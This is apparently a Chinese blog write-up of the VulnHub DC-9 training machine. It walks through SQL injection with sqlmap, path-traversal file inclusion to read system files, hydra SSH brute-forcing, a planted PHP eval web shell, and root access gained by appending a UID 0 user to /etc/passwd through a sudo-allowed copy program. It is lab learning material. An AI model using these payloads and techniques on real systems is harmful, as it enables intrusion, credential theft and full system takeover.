+++
title = "VulnHub DC-9 靶机渗透笔记"
date = 2026-12-02T02:35:00+08:00
draft = false
tags = ["VulnHub", "DC-9", "SQL注入", "文件包含", "SSH", "提权", "渗透测试"]
categories = ["渗透测试"]
summary = "VulnHub DC-9 通关记录：搜索框 SQL 注入拿到 admin 和 Staff 用户，登录后台后利用 manage.php 文件包含，hydra 爆破 SSH，最终通过 fredf 的 sudo test 复制文件，先拿 WebShell，再写 /etc/passwd 添加 UID 0 用户拿到 root。"
ShowToc = true
TocOpen = false
+++

> 环境：VMware Workstation · 靶机：VulnHub DC-9（192.168.72.139）｜ 攻击机：Kali Linux（192.168.72.128）｜ 目标：SQL 注入进入后台，LFI 收集信息，SSH 横向，sudo test 写文件提权到 root

## 写在前面

DC-9 的入口是 Staff Details 页面的搜索框，存在 SQL 注入。通过 sqlmap 能拿到 `users` 库和 `Staff` 库的数据，登录后台后 `manage.php` 存在文件包含。之后用 hydra 从泄露的密码中爆破出 SSH 账号，最终利用 `fredf` 的 `sudo test` 复制文件，把 PHP shell 写进 Web 根目录，再通过 `/etc/passwd` 添加 UID 0 用户拿到 root。

这篇按实际操作顺序记录，包括失败的文件包含、SSH 密钥尝试，以及最后为什么改 `/etc/passwd` 能成功。

## Flag 清单

| Flag | 位置 | 说明 |
|---|---|---|
| final | `/root` | 最终 flag |

## 1. 信息收集

找到 DC-9 的 IP：

![01.png](01.png)

扫描端口，发现开放了 22 和 80 端口：

![02.png](02.png)

其中 22 端口显示 filtered，80 端口是：

```text
Apache/2.4.38 (Debian)
```

浏览器访问：

![03.png](03.png)

## 2. 搜索框 SQL 注入

找到一处搜索栏：

![04.png](04.png)

尝试输入：

```text
'--+
```

发现返回了所有内容：

![05.png](05.png)

使用 sqlmap 测试：

![06.png](06.png)

```bash
sqlmap -r 1.txt --batch --level=5 --risk=3
```

查看数据库：

![07.png](07.png)

```bash
sqlmap -r 1.txt --batch -dbs
```

进一步枚举表：

![08.png](08.png)

```bash
sqlmap -r 1.txt --batch -D users --tables
```

查看 `UserDetails`：

![09.png](09.png)

```bash
sqlmap -r 1.txt --batch -D users -T UserDetails --dump-all
```

后续的 dump 结果：

![10.png](10.png)

![11.png](11.png)

![12.png](12.png)

![13.png](13.png)

拿到一批用户名和密码后，尝试任意组合，全部无法登录：

![14.png](14.png)

## 3. Staff 库与 admin 密码

查看 `Staff` 库：

![15.png](15.png)

```bash
sqlmap -r 1.txt --batch -D Staff -T Users --dump
```

找到 admin 的密码哈希：

![16.png](16.png)

```text
admin | 856f5de590ef37314e7c3bdf6f8a66dc
```

尝试用 John 破解失败：

![17.png](17.png)

后来确认了该 MD5 的原值，使用 admin 登录成功：

![18.png](18.png)

## 4. 登录后台与文件包含

登录后发现左下角出现：

```text
File does not exist
```

![19.png](19.png)

怀疑存在文件包含漏洞。结合目录扫描结果，得知包含的根目录位于：

```text
http://192.168.72.139/includes/
```

![20.png](20.png)

通过在前面添加 `../` 可以访问其他目录：

![21.png](21.png)

```text
/manage.php?file=../css/style.css
```

继续向上读取 Apache 配置：

![22.png](22.png)

```text
/manage.php?file=../../../../etc/apache2/apache2.conf
```

确认了 Web 根目录和日志路径，但尝试访问 access.log 失败：

![23.png](23.png)

日志包含这条路暂时没走通，转而做 SSH 信息收集。

## 5. SSH 用户与隐藏文件

使用 hydra，用之前得到的用户名和密码爆破 SSH：

![24.png](24.png)

得到 3 个可用账号。登录后查找 SUID 和 `sudo -l`，结果都差不多，没有直接可用的点：

![25.png](25.png)

![26.png](26.png)

![27.png](27.png)

尝试在 `/tmp/1.php` 写入 phpinfo，发现依然无法包含：

![28.png](28.png)

多次尝试后，在 `/home/janitor` 下找到隐藏文件：

![29.png](29.png)

```text
/home/janitor/.secrets-for-putin/
```

里面有一个密码列表：

![30.png](30.png)

```text
BamBam01
Passw0rd
smellycats
P0Lic#10-4
B4-Tru3-001
4uGU5T-NiGHts
```

用这组密码结合之前得到的用户名继续爆破，得到一个新的 SSH 账号：

![31.png](31.png)

## 6. fredf 与 sudo test

发现 `fredf` 可以无需密码 sudo 执行：

![32.png](32.png)

```text
User fredf may run the following commands on dc-9:
    (root) NOPASSWD: /opt/devstuff/dist/test/test
```

在 `/opt/devstuff` 下找到 `test.py` 源代码，发现它的逻辑是：

```text
读取第一个文件的内容
追加写入第二个文件
```

![33.png](33.png)

也就是说，只要能执行这个程序，就能以 root 身份把任意内容写入任意**已存在目录下的文件**。

## 7. 写 WebShell

先把 PHP 一句话写入 `/tmp/p.php`：

```php
<?php @eval($_POST['cmd']); ?>
```

然后使用 test 把它复制到 Web 根目录：

```bash
sudo /opt/devstuff/dist/test/test p.php /var/www/html/p.php
```

![34.png](34.png)

使用蚁剑连接成功：

![35.png](35.png)

```text
http://192.168.72.139/p.php
密码：cmd
```

## 8. 继续提权尝试

尝试建立反弹 shell，但目标没有 nc：

![36.png](36.png)

再次检查 SUID 和 sudo，也没有比其他账号更多的内容：

![37.png](37.png)

## 9. SSH 密钥为什么失败

改为尝试给 root 添加 SSH 公钥。先生成密钥：

![38.png](38.png)

查看公钥：

![39.png](39.png)

```bash
ssh-keygen -t ed25519
cat ~/.ssh/id_ed25519.pub
```

把公钥写入 `/tmp/ssh`：

![40.png](40.png)

然后尝试用 test 写入 root 的 `authorized_keys`：

```bash
sudo /opt/devstuff/dist/test/test ssh /root/.ssh/authorized_keys
```

结果失败：

```text
FileNotFoundError: [Errno 2] No such file or directory:
'/root/.ssh/authorized_keys'
```

![41.png](41.png)

失败原因不是 sshd 配置，也不是 key 格式，而是：

```text
/root/.ssh 目录不存在
```

`test.py` 只会打开目标文件并追加内容，**不会创建父目录**。  
`open('/root/.ssh/authorized_keys', 'a')` 只有在 `/root/.ssh` 已经存在时才能创建文件；父目录不存在就直接报 `FileNotFoundError`。

而当时只有 www-data shell，无法 `mkdir /root/.ssh`，所以这条 SSH key 路径走不通。

## 10. 改 /etc/passwd 添加 root 用户

既然 test 能写**已存在目录下的文件**，就换一个目标：`/etc/passwd`。

先用 openssl 生成密码哈希：

![42.png](42.png)

```bash
openssl passwd -1 root
```

把新用户拼成完整的 passwd 格式：

![43.png](43.png)

```text
root1:$1$nSBnSKRq$Kld8vxwfdkuxIIBT1EFvP1:0:0:root:/root:/bin/bash
```

写入 `/tmp/p`：

![44.png](44.png)

然后用 test 追加到 `/etc/passwd`：

```bash
sudo /opt/devstuff/dist/test/test p /etc/passwd
```

切换到新用户：

```bash
su root1
```

密码是 `root`，成功后：

```text
root@dc-9:/tmp# whoami
root
```

![45.png](45.png)

最后在 `/root` 下找到 `theflag.txt`：

![46.png](46.png)

Flag 内容是 `NICE WORK!!!`，同时还有 DC 系列的结束感谢。

## 总结

DC-9 的核心链路：

```text
搜索框 SQL 注入
→ sqlmap 拿到 users / Staff 数据
→ admin MD5 还原后登录
→ manage.php 文件包含
→ hydra 爆破 SSH
→ /home/janitor 隐藏文件泄露密码
→ fredf 可 sudo 执行 test
→ test 复制文件到 Web 根目录，拿 WebShell
→ SSH key 因 /root/.ssh 不存在失败
→ test 写 /etc/passwd，添加 UID 0 用户
→ su root1，拿到 root
```

两个关键点：

1. **test 只能写文件，不能创建目录**：  
   `/root/.ssh/authorized_keys` 失败是因为 `/root/.ssh` 不存在；`/etc/passwd` 能成功是因为父目录存在且文件已存在。
2. **SSH 密钥失败不是 sshd 禁止 root**：  
   默认 `PermitRootLogin prohibit-password` 允许 root 用密钥登录；真正卡住的是无法创建 `/root/.ssh` 目录和正确权限的 `authorized_keys`。
